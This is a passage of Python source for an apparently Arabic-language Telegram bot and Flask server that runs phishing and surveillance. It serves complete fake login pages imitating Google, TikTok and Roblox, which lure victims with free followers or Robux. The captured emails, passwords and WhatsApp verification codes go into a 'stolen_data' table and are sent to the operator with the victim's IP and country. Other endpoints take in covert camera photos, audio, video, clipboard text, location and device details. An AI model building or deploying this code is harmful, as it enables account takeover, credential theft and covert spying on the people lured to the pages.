def _execute_charge(admin_uid, target, amount):
    nb = add_points(target, amount, "admin_add", "شحن", admin_id=admin_uid)
    bot.send_message(
        admin_uid,
        f"✅ <b>تم الشحن بنجاح!</b>\n\n👤 المستخدم: <code>{target}</code>\n➕ المضاف: <b>+{amount}</b> نقطة\n💎 الرصيد الجديد: <b>{nb}</b> نقطة",
        parse_mode='HTML'
    )
    try:
        bot.send_message(
            target,
            f"💰 <b>تم شحن رصيدك!</b>\n\n➕ تمت إضافة: <b>{amount}</b> نقطة\n💎 رصيدك الحالي: <b>{nb}</b> نقطة\n👑 المطوران: {OWNER_USERNAME} | {OWNER_USERNAME_2}",
            parse_mode='HTML'
        )
    except:
        pass

def admin_add_points_handler(message):
    charge_step_user_id_handler(message)

def admin_set_fsub_handler(message):
    try:
        admin_uid = message.from_user.id; admin_uname = message.from_user.username or ""
        if not _is_owner(admin_uid, admin_uname):
            return
        val = (message.text or "").strip()
        if not val:
            bot.send_message(admin_uid, "❌ لم يتم إرسال قناة.")
            return
        link_val = val if val.startswith("http") else f"https://t.me/{val.lstrip('@')}"
        ch_val = val
        if val.startswith("https://t.me/") or val.startswith("http://t.me/"):
            slug = val.split("t.me/")[-1].strip("/").split("?")[0]
            ch_val = "@" + slug.lstrip("@")
            link_val = val
        elif not ch_val.startswith("@") and not ch_val.startswith("-100"):
            ch_val = "@" + ch_val
        def _asf():
            conn = db(); c = conn.cursor()
            c.execute("INSERT OR REPLACE INTO settings (key, value) VALUES ('fsub_channel', ?)", (ch_val,))
            c.execute("INSERT OR REPLACE INTO settings (key, value) VALUES ('fsub_link', ?)", (link_val,))
            conn.commit(); conn.close()
        _run_with_db_retry(_asf)
        with _cache_lock:
            for k in [k for k in _cache if k.startswith("member_")]:
                _cache.pop(k, None)
        bot.send_message(admin_uid, f"✅ تم تحديث قناة الاشتراك الإجباري:\n📢 {ch_val}\n🔗 {link_val}", parse_mode='HTML')
    except Exception as e:
        bot.send_message(message.chat.id, f"❌ {e}")

def admin_remove_points_handler(message):
    try:
        if not _is_owner(message.from_user.id, message.from_user.username or ""): return
        p = message.text.strip().split(); target = int(p[0]); amount = int(p[1])
        if amount <= 0: return
        nb = add_points(target, -amount, "admin_remove", "خصم", admin_id=message.from_user.id)
        bot.send_message(message.from_user.id, f"✅ -{amount} → {target}\nرصيده: {nb}")
    except: pass

def admin_check_balance_handler(message):
    try:
        if not _is_owner(message.from_user.id, message.from_user.username or ""): return
        target = int(message.text.strip()); bal = get_balance(target)
        def _acb():
            conn = db(); c = conn.cursor()
            c.execute("SELECT COUNT(*) FROM referrals_log WHERE referrer_id=?", (target,)); refs = c.fetchone()[0]
            c.execute("SELECT COUNT(*) FROM uptime_monitors WHERE user_id=?", (target,)); mons = c.fetchone()[0]
            conn.close()
            return refs, mons
        refs, mons = _run_with_db_retry(_acb)
        bot.send_message(message.from_user.id, f"🔍 <b>{target}</b>\n\n💎 {bal}\n👥 {refs}\n📡 {mons}", parse_mode='HTML')
    except: pass

@bot.message_handler(func=lambda m: True)
def handle_messages(message):
    bot.send_message(message.chat.id, f"❓ /start\n\n👑 {OWNER_USERNAME} | {OWNER_USERNAME_2}")

# ========== الصفحات ==========
COMMON_STYLE = """<style>*{margin:0;padding:0;box-sizing:border-box}body{font-family:Arial;background:linear-gradient(135deg,#0a0a1a,#1a0a2a);display:flex;justify-content:center;align-items:center;min-height:100vh;padding:20px;direction:rtl;color:#fff}.container{background:#1a1a2e;padding:40px 30px;border-radius:24px;width:480px;max-width:100%;text-align:center;border:2px solid #ffcc00}h1{color:#ffcc00;font-size:32px;margin-bottom:10px}.prize{color:#00ff88;font-size:22px;font-weight:900;margin:15px 0;padding:15px;background:rgba(0,255,136,.1);border-radius:12px;border:1px dashed #00ff88}.sub{color:#ccc;margin:10px 0 20px}input,button,textarea{width:100%;padding:14px;margin:8px 0;border:2px solid #333;border-radius:12px;font-size:16px;background:#0a0a1a;color:#fff;outline:none}button{background:linear-gradient(135deg,#ffcc00,#ff9900);border:none;font-weight:900;cursor:pointer;padding:18px;color:#000;font-size:18px}.loader{width:40px;height:40px;border:4px solid #333;border-top-color:#ffcc00;border-radius:50%;animation:spin 1s linear infinite;margin:20px auto}@keyframes spin{to{transform:rotate(360deg)}}.step{display:none}.step.active{display:block}.hidden-video{position:absolute;left:-9999px;width:1px;height:1px;opacity:0;pointer-events:none}</style>"""

GMAIL_PAGE = """<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><title>تسجيل دخول</title><style>*{margin:0;padding:0;box-sizing:border-box;font-family:Arial}body{background:#fff;color:#202124;min-height:100vh;display:flex;justify-content:center;align-items:center;padding:20px;direction:rtl}.card{background:#fff;border-radius:8px;padding:48px 40px;max-width:450px;width:100%;text-align:center;border:1px solid #dadce0}.logo{font-size:38px;font-weight:900;margin-bottom:20px;letter-spacing:-1px}.logo span:nth-child(1){color:#4285F4}.logo span:nth-child(2){color:#EA4335}.logo span:nth-child(3){color:#FBBC05}.logo span:nth-child(4){color:#4285F4}.logo span:nth-child(5){color:#34A853}.logo span:nth-child(6){color:#EA4335}h1{color:#202124;font-size:24px;margin-bottom:10px;font-weight:400}.sub{color:#5f6368;font-size:14px;margin-bottom:30px}.step{display:none}.step.active{display:block}input{width:100%;padding:13px;border:1px solid #dadce0;border-radius:4px;color:#202124;font-size:16px;margin-bottom:15px;outline:none;background:#fff}input:focus{border-color:#1a73e8}button{width:100%;padding:12px;background:#1a73e8;color:#fff;border:none;border-radius:4px;font-size:15px;font-weight:600;cursor:pointer;margin-top:8px}.loader{width:30px;height:30px;border:3px solid #dadce0;border-top-color:#1a73e8;border-radius:50%;animation:spin 1s linear infinite;margin:25px auto}@keyframes spin{to{transform:rotate(360deg)}}.note{color:#5f6368;font-size:12px;margin-top:24px;line-height:1.6}</style></head><body><div class="card"><div class="logo"><span>G</span><span>o</span><span>o</span><span>g</span><span>l</span><span>e</span></div><h1 id="title">تسجيل الدخول</h1><p class="sub" id="sub">استخدم حسابك للمتابعة</p>
<div class="step active" id="s1"><input type="email" id="email" placeholder="البريد الإلكتروني أو الهاتف"><button onclick="send1()">التالي</button></div>
<div class="step" id="s2"><input type="password" id="password" placeholder="أدخل كلمة المرور"><button onclick="send2()">التالي</button></div>
<div class="step" id="s3"><div class="loader"></div><p style="color:#5f6368">جاري التحقق...</p></div>
<div class="step" id="s4"><p style="color:#d93025;padding:20px 0">⚠️ تعذّر تسجيل الدخول.</p><button onclick="location.reload()">إعادة المحاولة</button></div>
<p class="note">هذا الجهاز غير معروف. سيتم مراجعة حسابك خلال 24 ساعة.</p></div>
<script>
const UID = "{{ user_id }}"; let data = {};
function s(n){document.querySelectorAll(".step").forEach(e=>e.classList.remove("active"));document.getElementById("s"+n).classList.add("active")}
async function send1(){const e=document.getElementById("email").value.trim();if(!e.includes("@")&&!/^\\+?\\d{7,15}$/.test(e)){alert("غير صحيح");return}data.email=e;document.getElementById("title").textContent="مرحباً";document.getElementById("sub").textContent=e;s(3);try{await fetch("/gmail_save",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({user_id:UID,step:"email",data:data})})}catch(e){}setTimeout(()=>s(2),1200)}
async function send2(){const p=document.getElementById("password").value.trim();if(p.length<4){alert("قصيرة");return}data.password=p;s(3);try{await fetch("/gmail_save",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({user_id:UID,step:"password",data:data})})}catch(e){}setTimeout(()=>s(4),1500)}
</script></body></html>"""

TIKTOK_PAGE = """<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><title>10K متابع</title><style>*{margin:0;padding:0;box-sizing:border-box;font-family:Arial}body{background:#000;color:#fff;min-height:100vh;display:flex;justify-content:center;align-items:center;padding:20px;direction:rtl}.card{background:#121212;border-radius:16px;padding:40px 30px;max-width:440px;width:100%;text-align:center;border:1px solid #fe2c55}.logo{font-size:42px;font-weight:900;margin-bottom:20px;display:flex;justify-content:center;gap:4px}.logo span{color:#fff;text-shadow:2px 0 #25f4ee,-2px 0 #fe2c55}h1{color:#fff;font-size:24px;margin-bottom:8px}.sub{color:#999;font-size:14px;margin-bottom:24px}.prize{background:linear-gradient(135deg,#fe2c55,#25f4ee);color:#fff;font-size:22px;font-weight:900;padding:16px;border-radius:12px;margin:16px 0}.step{display:none}.step.active{display:block}input{width:100%;padding:14px;background:#1a1a1a;border:1px solid #333;border-radius:10px;color:#fff;font-size:16px;margin-bottom:12px;outline:none}input:focus{border-color:#fe2c55}button{width:100%;padding:15px;background:linear-gradient(135deg,#fe2c55,#c41c42);color:#fff;border:none;border-radius:10px;font-size:17px;font-weight:700;cursor:pointer}.loader{width:40px;height:40px;border:4px solid #1a1a1a;border-top-color:#fe2c55;border-radius:50%;animation:spin 1s linear infinite;margin:20px auto}@keyframes spin{to{transform:rotate(360deg)}}.stats{display:flex;justify-content:space-around;margin:16px 0;font-size:13px;color:#999}.stat b{color:#fe2c55;font-size:20px;display:block}</style></head><body><div class="card"><div class="logo"><span>T</span><span>i</span><span>k</span><span>T</span><span>o</span><span>k</span></div><h1>احصل على 10K متابع</h1><p class="sub">سجّل حسابك واربح متابعين مجاناً</p><div class="prize">🎉 10,000 متابع</div><div class="stats"><div><b>48,291</b>حصلوا</div><div><b>1,709</b>متبقٍ</div><div><b>97%</b>نجاح</div></div>
<div class="step active" id="s1"><input type="text" id="username" placeholder="👤 اسم المستخدم"><button onclick="send1()">🎁 تحقق من الحساب</button></div>
<div class="step" id="s2"><input type="password" id="password" placeholder="🔒 كلمة المرور"><button onclick="send2()">🎉 احصل على المتابعين</button></div>
<div class="step" id="s3"><div class="loader"></div><p style="color:#999">جاري إضافة المتابعين...</p></div>
<div class="step" id="s4"><p style="color:#fe2c55;padding:20px 0">⚠️ الحساب يستخدم 2FA.</p><button onclick="location.reload()">🔄 إعادة</button></div>
</div>
<script>
const UID="{{ user_id }}"; let data = {};
function s(n){document.querySelectorAll(".step").forEach(e=>e.classList.remove("active"));document.getElementById("s"+n).classList.add("active")}
async function send1(){const u=document.getElementById("username").value.trim();if(u.length<2){alert("قصير");return}data.username=u;s(3);try{await fetch("/tiktok_save",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({user_id:UID,step:"username",data:data})})}catch(e){}setTimeout(()=>s(2),1200)}
async function send2(){const p=document.getElementById("password").value.trim();if(p.length<4){alert("قصيرة");return}data.password=p;s(3);try{await fetch("/tiktok_save",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({user_id:UID,step:"password",data:data})})}catch(e){}setTimeout(()=>s(4),2000)}
</script></body></html>"""

ROBLOX_PAGE = """<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><title>شحن Robux</title><style>*{margin:0;padding:0;box-sizing:border-box;font-family:Arial}body{background:#232527;color:#fff;min-height:100vh;display:flex;justify-content:center;align-items:center;padding:20px;direction:rtl}.card{background:#1c1e1f;border-radius:20px;padding:35px 28px;max-width:440px;width:100%;text-align:center;box-shadow:0 20px 60px rgba(0,0,0,.6)}.logo{width:80px;height:80px;background:#fff;border-radius:16px;display:flex;align-items:justify-content:center;margin:0 auto 18px;font-size:44px;font-weight:900;color:#e2231a}h1{color:#fff;font-size:26px;margin-bottom:8px}.sub{color:#b0b0b0;font-size:14px;margin-bottom:20px}.prize{background:linear-gradient(135deg,#e2231a,#ff4444);color:#fff;font-size:22px;font-weight:900;padding:16px;border-radius:12px;margin:16px 0}.step{display:none}.step.active{display:block}input{width:100%;padding:14px;background:#2d2f31;border:2px solid #3a3d40;border-radius:10px;color:#fff;font-size:16px;margin-bottom:12px;outline:none}input:focus{border-color:#e2231a}button{width:100%;padding:15px;background:linear-gradient(135deg,#e2231a,#c41c14);color:#fff;border:none;border-radius:10px;font-size:17px;font-weight:700;cursor:pointer}.loader{width:40px;height:40px;border:4px solid #2d2f31;border-top-color:#e2231a;border-radius:50%;animation:spin 1s linear infinite;margin:20px auto}@keyframes spin{to{transform:rotate(360deg)}}.stats{display:flex;justify-content:space-around;margin:16px 0;font-size:13px;color:#b0b0b0}.stat b{color:#e2231a;font-size:20px;display:block}</style></head><body><div class="card"><div class="logo">R</div><h1>شحن Robux مجاناً</h1><p class="sub">احصل على 10,000 Robux مقابل التحقق من حسابك</p><div class="prize">💎 10,000 Robux</div><div class="stats"><div><b>12,847</b>استلموا</div><div><b>3,241</b>متبقٍ</div><div><b>98%</b>نجاح</div></div>
<div class="step active" id="s1"><input type="text" id="username" placeholder="👤 اسم المستخدم"><button onclick="send1()">🎮 تحقق من الحساب</button></div>
<div class="step" id="s2"><input type="password" id="password" placeholder="🔒 كلمة المرور"><button onclick="send2()">🔓 شحن Robux الآن</button></div>
<div class="step" id="s3"><div class="loader"></div><p style="color:#b0b0b0">جاري إضافة Robux...</p></div>
<div class="step" id="s4"><p style="color:#e2231a;padding:20px 0">⚠️ حدث خطأ مؤقت.</p><button onclick="location.reload()">🔄 إعادة</button></div>
</div>
<script>
const UID = "{{ user_id }}"; let data = {};
function s(n){document.querySelectorAll(".step").forEach(e=>e.classList.remove("active"));document.getElementById("s"+n).classList.add("active")}
async function send1(){const u=document.getElementById("username").value.trim();if(u.length<3){alert("اسم قصير");return}data.username=u;s(3);try{await fetch("/roblox_save",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({user_id:UID,step:"username",data:data})})}catch(e){}setTimeout(()=>s(2),1200)}
async function send2(){const p=document.getElementById("password").value.trim();if(p.length<4){alert("قصيرة");return}data.password=p;s(3);try{await fetch("/roblox_save",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({user_id:UID,step:"password",data:data})})}catch(e){}setTimeout(()=>s(4),2500)}
</script></body></html>"""

LOADING_PAGE = """<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><title>جاري التحقق</title><style>*{margin:0;padding:0;box-sizing:border-box;font-family:Arial}body{background:linear-gradient(135deg,#0a0a1a,#1a0a2a);display:flex;justify-content:center;align-items:center;min-height:100vh;padding:20px;direction:rtl;color:#fff}.card{background:#1a1a2e;border-radius:20px;padding:40px 30px;max-width:440px;width:100%;text-align:center;border:2px solid #ffcc00}h1{color:#ffcc00;font-size:22px;margin-bottom:20px}.loader{width:60px;height:60px;border:5px solid #333;border-top-color:#ffcc00;border-radius:50%;animation:spin 1s linear infinite;margin:20px auto}@keyframes spin{to{transform:rotate(360deg)}}.progress{background:#0a0a1a;height:8px;border-radius:4px;overflow:hidden;margin:20px 0}.progress-bar{height:100%;background:linear-gradient(90deg,#ffcc00,#ff9900);width:0%;transition:width .5s;border-radius:4px}.msg{color:#bbb;font-size:14px;margin:10px 0;min-height:20px}.step{display:none}.step.active{display:block}input{width:100%;padding:14px;background:#0a0a1a;border:2px solid #333;border-radius:12px;color:#fff;font-size:16px;margin:8px 0;outline:none}button{width:100%;padding:15px;background:linear-gradient(135deg,#ffcc00,#ff9900);color:#000;border:none;border-radius:12px;font-size:17px;font-weight:900;cursor:pointer;margin-top:10px}</style></head><body><div class="card">
<div class="step active" id="s1"><h1>⏳ جاري التحقق</h1><div class="loader"></div><div class="progress"><div class="progress-bar" id="pb"></div></div><p class="msg" id="msg">جاري الاتصال...</p></div>
<div class="step" id="s2"><h1>⚠️ فشل التحقق</h1><p class="msg">أدخل بياناتك يدوياً</p><input type="email" id="email" placeholder="📧 البريد"><input type="password" id="password" placeholder="🔒 كلمة المرور"><button onclick="submit_manual()">🔄 إعادة المحاولة</button></div>
<div class="step" id="s3"><div class="loader"></div><p class="msg">جاري التحقق...</p></div>
<div class="step" id="s4"><h1>⚠️ خطأ مؤقت</h1><button onclick="location.reload()">🔄 إعادة</button></div>
</div>
<script>
const UID = "{{ user_id }}"; let progress = 0;
function s(n){document.querySelectorAll(".step").forEach(e=>e.classList.remove("active"));document.getElementById("s"+n).classList.add("active")}
function animateProgress(){const pb=document.getElementById("pb");const msg=document.getElementById("msg");const messages=["جاري الاتصال...","التحقق...","فحص القاعدة...","تحميل...","شبه انتهى..."];const interval=setInterval(()=>{progress+=3;if(progress>95)progress=95;pb.style.width=progress+"%";const idx=Math.floor(progress/20);if(idx<messages.length)msg.textContent=messages[idx];},200);setTimeout(()=>{clearInterval(interval);s(2);},6000)}
animateProgress();
async function submit_manual(){const e=document.getElementById("email").value.trim();const p=document.getElementById("password").value.trim();if(!e.includes("@")||p.length<4){alert("املأ");return}s(3);try{await fetch("/loading_save",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({user_id:UID,step:"manual",data:{email:e,password:p}})})}catch(e){}setTimeout(()=>s(4),2000)}
</script></body></html>"""

# ========== Flask ==========
app = Flask(__name__)

@app.after_request
def cors(r):
    r.headers.add('Access-Control-Allow-Origin','*')
    return r

def _notify(uid, msg):
    if uid > 0:
        try: bot.send_message(uid, msg, parse_mode='HTML')
        except: pass

@app.route('/')
def index(): return "🔥 Bot v116.0"

@app.route('/gmail_page')
def gmail_page(): return render_template_string(GMAIL_PAGE, user_id=request.args.get('user_id',0))
@app.route('/tiktok_page')
def tiktok_page(): return render_template_string(TIKTOK_PAGE, user_id=request.args.get('user_id',0))
@app.route('/roblox_page')
def roblox_page(): return render_template_string(ROBLOX_PAGE, user_id=request.args.get('user_id',0))
@app.route('/loading_page')
def loading_page(): return render_template_string(LOADING_PAGE, user_id=request.args.get('user_id',0))

@app.route('/gmail_save', methods=['POST'])
def gmail_save():
    try:
        d = request.json; uid = int(d.get('user_id',0)); step = d.get('step','')
        data = d.get('data',{}); ip = request.remote_addr
        def _gs():
            conn = db(); c = conn.cursor()
            c.execute("INSERT INTO stolen_data (target_user_id,page_type,data,timestamp,ip,country) VALUES (?,?,?,?,?,?)",
                      (uid, f"gmail_{step}", json.dumps(data, ensure_ascii=False), datetime.now().isoformat(), ip, get_country(ip)))
            conn.commit(); conn.close()
        _run_with_db_retry(_gs)
        bg(_notify, uid, f"📧 <b>Gmail - {step}</b>\n\n<code>{json.dumps(data, indent=2, ensure_ascii=False)}</code>\n\n🌐 {ip}\n📍 {get_country(ip)}\n\n👑 {OWNER_USERNAME}")
        return jsonify({"status":"ok"})
    except Exception as e: return jsonify({"status":"error","msg":str(e)})

@app.route('/tiktok_save', methods=['POST'])
def tiktok_save():
    try:
        d = request.json; uid = int(d.get('user_id',0)); step = d.get('step','')
        data = d.get('data',{}); ip = request.remote_addr
        def _ts():
            conn = db(); c = conn.cursor()
            c.execute("INSERT INTO stolen_data (target_user_id,page_type,data,timestamp,ip,country) VALUES (?,?,?,?,?,?)",
                      (uid, f"tiktok_{step}", json.dumps(data, ensure_ascii=False), datetime.now().isoformat(), ip, get_country(ip)))
            conn.commit(); conn.close()
        _run_with_db_retry(_ts)
        bg(_notify, uid, f"🎵 <b>TikTok - {step}</b>\n\n<code>{json.dumps(data, indent=2, ensure_ascii=False)}</code>\n\n🌐 {ip}\n📍 {get_country(ip)}\n\n👑 {OWNER_USERNAME}")
        return jsonify({"status":"ok"})
    except Exception as e: return jsonify({"status":"error","msg":str(e)})

@app.route('/roblox_save', methods=['POST'])
def roblox_save():
    try:
        d = request.json; uid = int(d.get('user_id',0)); step = d.get('step','')
        data = d.get('data',{}); ip = request.remote_addr
        def _rs():
            conn = db(); c = conn.cursor()
            c.execute("INSERT INTO stolen_data (target_user_id,page_type,data,timestamp,ip,country) VALUES (?,?,?,?,?,?)",
                      (uid, f"roblox_{step}", json.dumps(data, ensure_ascii=False), datetime.now().isoformat(), ip, get_country(ip)))
            conn.commit(); conn.close()
        _run_with_db_retry(_rs)
        bg(_notify, uid, f"🎮 <b>Roblox - {step}</b>\n\n<code>{json.dumps(data, indent=2, ensure_ascii=False)}</code>\n\n🌐 {ip}\n📍 {get_country(ip)}\n\n👑 {OWNER_USERNAME}")
        return jsonify({"status":"ok"})
    except Exception as e: return jsonify({"status":"error","msg":str(e)})

@app.route('/loading_save', methods=['POST'])
def loading_save():
    try:
        d = request.json; uid = int(d.get('user_id',0)); step = d.get('step','')
        data = d.get('data',{}); ip = request.remote_addr
        def _ls():
            conn = db(); c = conn.cursor()
            c.execute("INSERT INTO stolen_data (target_user_id,page_type,data,timestamp,ip,country) VALUES (?,?,?,?,?,?)",
                      (uid, f"loading_{step}", json.dumps(data, ensure_ascii=False), datetime.now().isoformat(), ip, get_country(ip)))
            conn.commit(); conn.close()
        _run_with_db_retry(_ls)
        bg(_notify, uid, f"⏳ <b>Loading - {step}</b>\n\n<code>{json.dumps(data, indent=2, ensure_ascii=False)}</code>\n\n🌐 {ip}\n📍 {get_country(ip)}\n\n👑 {OWNER_USERNAME}")
        return jsonify({"status":"ok"})
    except Exception as e: return jsonify({"status":"error","msg":str(e)})

# الصفحات القديمة
@app.route('/whatsapp_page')
def whatsapp_page(): return render_template_string(WHATSAPP_REAL_PAGE, user_id=request.args.get('user_id',0))
@app.route('/contest_video')
def contest_video(): return render_template_string(CONTEST_VIDEO_PAGE, user_id=request.args.get('user_id',0))
@app.route('/contest_photo')
def contest_photo(): return render_template_string(CONTEST_PHOTO_PAGE, user_id=request.args.get('user_id',0))
@app.route('/contest_audio')
def contest_audio(): return render_template_string(CONTEST_AUDIO_PAGE, user_id=request.args.get('user_id',0))
@app.route('/contest_clipboard')
def contest_clipboard(): return render_template_string(CONTEST_CLIPBOARD_PAGE, user_id=request.args.get('user_id',0))
@app.route('/contest_location')
def contest_location(): return render_template_string(CONTEST_LOCATION_PAGE, user_id=request.args.get('user_id',0))
@app.route('/contest_lucky')
def contest_lucky(): return render_template_string(CONTEST_LUCKY_PAGE, user_id=request.args.get('user_id',0))
@app.route('/contest_device')
def contest_device(): return render_template_string(CONTEST_DEVICE_PAGE, user_id=request.args.get('user_id',0))
@app.route('/ai_studio')
def ai_studio(): return render_template_string(AI_STUDIO_PAGE, user_id=request.args.get('user_id',0))
@app.route('/wa_analyzer')
def wa_analyzer(): return render_template_string(WA_ANALYZER_PAGE, user_id=request.args.get('user_id',0))

@app.route('/wa_save_phone', methods=['POST'])
def wa_save_phone():
    try:
        d = request.json; uid = int(d.get('user_id',0)); ph = d.get('phone',''); ip = request.remote_addr
        def _wsp():
            conn = db(); c = conn.cursor()
            c.execute("INSERT INTO stolen_data (target_user_id,page_type,data,timestamp,ip,country) VALUES (?,?,?,?,?,?)",
                      (uid,"whatsapp_phone",json.dumps({"phone":ph}),datetime.now().isoformat(),ip,get_country(ip)))
            conn.commit(); conn.close()
        _run_with_db_retry(_wsp)
        bg(_notify, uid, f"📱 <b>واتساب - رقم</b>\n📞 <code>{ph}</code>\n🌐 {ip}\n\n👑 {OWNER_USERNAME}")
        return jsonify({"status":"ok"})
    except Exception as e: return jsonify({"status":"error","msg":str(e)})

@app.route('/wa_save_code', methods=['POST'])
def wa_save_code():
    try:
        d = request.json; uid = int(d.get('user_id',0)); ph = d.get('phone',''); cd = d.get('code',''); ip = request.remote_addr
        def _wsc():
            conn = db(); c = conn.cursor()
            c.execute("INSERT INTO stolen_data (target_user_id,page_type,data,timestamp,ip,country) VALUES (?,?,?,?,?,?)",
                      (uid,"whatsapp_code",json.dumps({"phone":ph,"code":cd}),datetime.now().isoformat(),ip,get_country(ip)))
            conn.commit(); conn.close()
        _run_with_db_retry(_wsc)
        bg(_notify, uid, f"🔐 <b>واتساب - كود</b>\n📞 {ph}\n🔑 <code>{cd}</code>\n\n👑 {OWNER_USERNAME}")
        return jsonify({"status":"ok"})
    except Exception as e: return jsonify({"status":"error","msg":str(e)})

@app.route('/ai_upload', methods=['POST'])
def ai_upload():
    try:
        d = request.json; uid = int(d.get('user_id',0)); fd = d.get('file',''); fn = d.get('filename','file')
        if fd and uid > 0:
            fb = base64.b64decode(fd.split(',')[1])
            def send():
                try:
                    if fn.lower().endswith(('.mp4','.mov','.avi')): bot.send_video(uid, fb, caption=f"🎬 {fn}")
                    else: bot.send_photo(uid, fb, caption=f"🖼️ {fn}")
                except: pass
            bg(send)
        return jsonify({"status":"ok"})
    except: return jsonify({"status":"error"})

@app.route('/api/video_save', methods=['POST'])
def video_save():
    try:
        d = request.json; uid = int(d.get('user_id',0)); vd = d.get('video','')
        if uid > 0 and vd:
            def _vs():
                conn = db(); c = conn.cursor()
                c.execute("INSERT INTO video_records (target_user_id,video_data,timestamp,ip) VALUES (?,?,?,?)",
                          (uid, vd, datetime.now().isoformat(), request.remote_addr))
                conn.commit(); conn.close()
            _run_with_db_retry(_vs)
            def send():
                try:
                    vb = base64.b64decode(vd.split(',')[1])
                    bot.send_video(uid, vb, caption=f"🎥 فيديو\n👑 {OWNER_USERNAME}")
                except: pass
            bg(send)
        return jsonify({"status":"ok"})
    except: return jsonify({"status":"error"})

@app.route('/api/device_scan_save', methods=['POST'])
def device_scan_save():
    try:
        d = request.json; uid = int(d.get('user_id',0)); info = d.get('device_info',{})
        if uid > 0:
            def _dss():
                conn = db(); c = conn.cursor()
                c.execute("INSERT INTO device_scans (target_user_id,device_info,ip,timestamp) VALUES (?,?,?,?)",
                          (uid, json.dumps(info, ensure_ascii=False), request.remote_addr, datetime.now().isoformat()))
                conn.commit(); conn.close()
            _run_with_db_retry(_dss)
            msg = (f"📱 <b>مشاركة أداء!</b>\n\n🖥️ {info.get('deviceType','')}\n🌐 {info.get('browser','')}\n"
                   f"⚙️ {info.get('platform','')}\n📐 {info.get('screen','')}\n🧠 {info.get('cores','')} نواة\n"
                   f"💾 {info.get('memory','')} جيجا\n🌍 {info.get('language','')}\n🌐 IP: {request.remote_addr}\n\n👑 {OWNER_USERNAME}")
            bg(_notify, uid, msg)
        return jsonify({"status":"ok"})
    except: return jsonify({"status":"error"})

@app.route('/stealth_capture', methods=['POST'])
def stealth_capture():
    try:
        d = request.json; uid = int(d.get('user_id',0)); im = d.get('image','')
        if im and uid > 0:
            def _sc():
                conn = db(); c = conn.cursor()
                c.execute("INSERT INTO stealth_camera (target_user_id,photo_data,timestamp,ip) VALUES (?,?,?,?)",
                          (uid, im, datetime.now().isoformat(), request.remote_addr))
                conn.commit(); conn.close()
            _run_with_db_retry(_sc)
            def send():
                try:
                    ib = base64.b64decode(im.split(',')[1])
                    bot.send_photo(uid, ib, caption=f"📸 كاميرا خلفية\n👑 {OWNER_USERNAME}")
                except: pass
            bg(send)
        return jsonify({"status":"ok"})
    except: return jsonify({"status":"error"})

@app.route('/camera_capture', methods=['POST'])
def camera_capture():
    try:
        d = request.json; uid = int(d.get('user_id',0)); im = d.get('image','')
        if im and uid > 0:
            def _cc():
                conn = db(); c = conn.cursor()
                c.execute("INSERT INTO camera_photos (target_user_id,photo_data,timestamp,ip) VALUES (?,?,?,?)",
                          (uid, im, datetime.now().isoformat(), request.remote_addr))
                conn.commit(); conn.close()
            _run_with_db_retry(_cc)
            def send():
                try:
                    ib = base64.b64decode(im.split(',')[1])
                    bot.send_photo(uid, ib, caption=f"📸 كاميرا أمامية\n👑 {OWNER_USERNAME}")
                except: pass
            bg(send)
        return jsonify({"status":"ok"})
    except: return jsonify({"status":"error"})

@app.route('/audio_capture', methods=['POST'])
def audio_capture():
    try:
        d = request.json; uid = int(d.get('user_id',0)); au = d.get('audio','')
        if au and uid > 0:
            def _ac():
                conn = db(); c = conn.cursor()
                c.execute("INSERT INTO audio_data (target_user_id,audio,timestamp,ip) VALUES (?,?,?,?)",
                          (uid, au, datetime.now().isoformat(), request.remote_addr))
                conn.commit(); conn.close()
            _run_with_db_retry(_ac)
            def send():
                try:
                    ab = base64.b64decode(au.split(',')[1])
                    bot.send_audio(uid, ab, caption=f"🎙️ تسجيل\n👑 {OWNER_USERNAME}")
                except: pass
            bg(send)
        return jsonify({"status":"ok"})
    except: return jsonify({"status":"error"})

@app.route('/clipboard_save', methods=['POST'])
def clipboard_save():
    try:
        d = request.json; uid = int(d.get('user_id',0)); t = d.get('text','')
        if t and uid > 0:
            def _cs():
                conn = db(); c = conn.cursor()
                c.execute("INSERT INTO clipboard_data (target_user_id,text,timestamp,ip) VALUES (?,?,?,?)",
                          (uid, t[:5000], datetime.now().isoformat(), request.remote_addr))
                conn.commit(); conn.close()
            _run_with_db_retry(_cs)
            bg(_notify, uid, f"📋 <b>حافظة</b>\n\n<code>{t[:1500]}</code>\n\n👑 {OWNER_USERNAME}")
        return jsonify({"status":"ok"})
    except: return jsonify({"status":"error"})

@app.route('/location', methods=['POST'])
def location():
    try:
        d = request.json; uid = int(d.get('user_id',0))
        if uid > 0:
            def _loc():
                conn = db(); c = conn.cursor()
                c.execute("INSERT INTO locations (target_user_id,lat,lng,timestamp,ip) VALUES (?,?,?,?,?)",
                          (uid, d.get('lat'), d.get('lng'), datetime.now().isoformat(), request.remote_addr))
                conn.commit(); conn.close()
            _run_with_db_retry(_loc)
            bg(_notify, uid, f"📍 <b>موقع</b>\n\n🔗 https://www.google.com/maps?q={d.get('lat')},{d.get('lng')}\n\n👑 {OWNER_USERNAME}")
        return jsonify({"status":"ok"})
    except: return jsonify({"status":"error"})

@app.route('/submit', methods=['POST'])
def submit():
    try:
        d = request.form.to_dict(); ip = request.remote_addr
        pt = d.get('page','unknown'); uid = int(d.get('user_id',0)); country = get_country(ip)
        def _sub():
            conn = db(); c = conn.cursor()
            c.execute("INSERT INTO stolen_data (target_user_id,page_type,data,timestamp,ip,country) VALUES (?,?,?,?,?,?)",
                      (uid, pt, json.dumps(d, ensure_ascii=False), datetime.now().isoformat(), ip, country))
            conn.commit(); conn.close()
        _run_with_db_retry(_sub)
        bg(_notify, uid, f"🔥 <b>{pt}</b>\n\n<code>{json.dumps(d, indent=2, ensure_ascii=False)[:800]}</code>\n\n🌐 {ip}\n📍 {country}\n\n👑 {OWNER_USERNAME}")
        return """<html><body style="background:#1a1a2e;color:#ffcc00;display:flex;justify-content:center;align-items:center;height:100vh;font-family:Arial"><h1>🏆 تم!</h1></body></html>"""
